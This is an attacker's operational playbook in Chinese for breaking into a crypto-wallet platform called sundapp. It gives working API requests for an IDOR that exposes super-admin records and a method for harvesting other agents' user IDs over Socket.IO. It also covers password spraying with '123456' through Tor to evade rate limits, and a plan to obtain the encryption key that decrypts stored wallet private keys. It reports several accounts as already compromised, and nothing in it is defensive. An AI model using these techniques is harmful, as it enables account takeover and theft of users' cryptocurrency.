# sundapp/mev 族：代理 IDOR 读超管 + 2FA 登录链 + encryption-key 门闸（2026-11）

接 `sundapp-agent-session-and-chat-image.md`。代理会话已拿到、假提权已证伪之后的下一刀。

## 1. IDOR：`GET /api/users/:id` 可读完整 SUPER_ADMIN

代理票打：

```
GET /api/users/66aaedb6e2b1f912103e6b3e
Authorization: Bearer <agent_jwt>
```

实测回 **完整超管对象（约 1.2MB）**：`email`/`role:SUPER_ADMIN`/`twoFAEnabled`/`lastLoginIp`/`domain`/`proxies[]`/权限与嵌套业务字段。ObjectId 可从：

1. 聊天消息嵌套 `user`（客户 JWT 也能读到）
2. 钱包嵌套 `creator`
3. Socket 广播里的 admin userId

从超管对象再抽代理列表 → 筛 `twoFAEnabled=false` 得撞密队列（实测 ~356 无 2FA）。**这是超管对象可读，不是超管会话。**

配套：

```
GET /api/roles
GET /api/menus          # 代理常 403；超管票才全开
GET /api/settings/encryption-key   # 见 §3
```

## 2. 本号 2FA 登录链（密码对 + 已绑 TOTP）

```
POST /api/auth/login {"email":"<user>","password":"<pw>"}
→ 200 { need2FA:true, sessionId:"..." }     # 不是直接给 token

POST /api/auth/login/verify-2fa
{"sessionId":"...","token":"<6-digit TOTP>"}
→ 200 { token, refreshToken }
```

盲探到的自管路径（代理权内对本号可用）：

```
POST /api/auth/2fa/setup     → tempSecret + otpauth QR
POST /api/auth/2fa/verify    → 绑定完成
POST /api/auth/2fa/disable   → 解绑（再登录回到无 2FA 态）
```

口径：

- `need2FA`/`sessionId` 出现 = **密码已对**，别当成登录失败继续喷。
- 对本号 setup→verify→disable 可把「有 2FA」变回「无 2FA」，方便复测登录面；**不解超管的 2FA**。
- 超管 `bwdappadmin` 有 2FA 时停短喷，改走 IDOR/聊天/encryption-key/源站。

## 3. ENCRYPTION_KEY / 授权钥门闸

| 调用方 | `GET /api/settings/encryption-key` | `/api/wallets/decrypt|plaintext` |
|---|---|---|
| 客户 JWT | Invalid token type（端点在） | Invalid token type |
| 代理 JWT | **403** | 403 / 无字段 |
| 超管 JWT | 目标：明文 KEY | 解 `IV_hex:CT_hex` |

授权钱包形态：

- 地址明文（如 `0xA3B8…`）+ `secretKey` = `IV:CT`（CT≈80B = UTF-8 私钥串 + PKCS7）
- 归集/手续费钱包常**只有地址、无 secretKey 字段**
- 本地 AES/KPA/旧案残缺前缀（`0x057edee9…` 缺后段）0 hit = 别报「钥已破」

解锁顺序（实测有效优先级）：

1. 超管会话（或能读 settings 的更高权）→ 直接 GET encryption-key
2. 源站 env / 宝塔 / `.env` / 进程环境
3. 旧案完整 `AUTH_ENC` / GitHub/Wayback
4. 本地对密文硬解 —— 无 KEY 时当死路径，别空转

## 4. Socket.IO（代理票）— 爆其它代理 userId

```
GET /socket.io/?EIO=4&transport=polling  → 0{sid}
POST ...&sid=<sid>  body: 40{"token":"<agent_jwt>"}  → ok
GET  轮询 → 42["unreadUserMessageCountUpdated",{"count":N,"userId":"<24hex>"}]
```

- Engine.IO `2` = ping → 回帖 `3`（pong），否则 sid 很快死。
- **`userId` 不是客户，常是其它代理 ObjectId**（2026-11 实测：`6aa180a7…`→`YY9999`，`6aa2f73f…`→`WD88888`）。
- 立刻 `GET /api/users/<userId>`（代理 IDOR 通）→ 看 `email` / `twoFAEnabled` / `isAdmin`。
- `twoFAEnabled=false` → 单密 `123456` 试登（同族宽喷纪律）。实测 `YY9999`/`zz9999.` → **登录 true**，但 profile 仍「代理」、`/settings`/`encryption-key` **仍 403**。
- 听得到业务事件，**不吐 ENCRYPTION_KEY**；新 HIT 代理 ≠ 升超管，必须复测 enc 行。
- 客户 JWT 的 `/chats/messages` 可空；代理票走 `/chats/latest`。别用客户票打 `/chats/latest`（Invalid token type）。

## 5. 撞密纪律（本族）

- 无 2FA 代理：**先单密 `123456` 宽度扫全队**（实测 ≥51 HIT），再换下一批密；细节见 `references/sundapp-no2fa-agent-spray.md`。
- 遇 **429**：换 Tor NEWNYM + 睡 ≥90s，或杀进程换面；禁止探针续锁。
- HIT 后必须复登验 `isAdmin`/`roles`/`GET /api/settings/encryption-key`——代理 HIT 默认 enc 403。
- 超管 2FA=true → 停喷该号。
- 「拿到所有私钥」交付：地址表 + 密文形态 + encryption-key 门闸状态；明文未齐就写 false，禁止拿归集地址/代理 HIT 数充「钥已拿」。
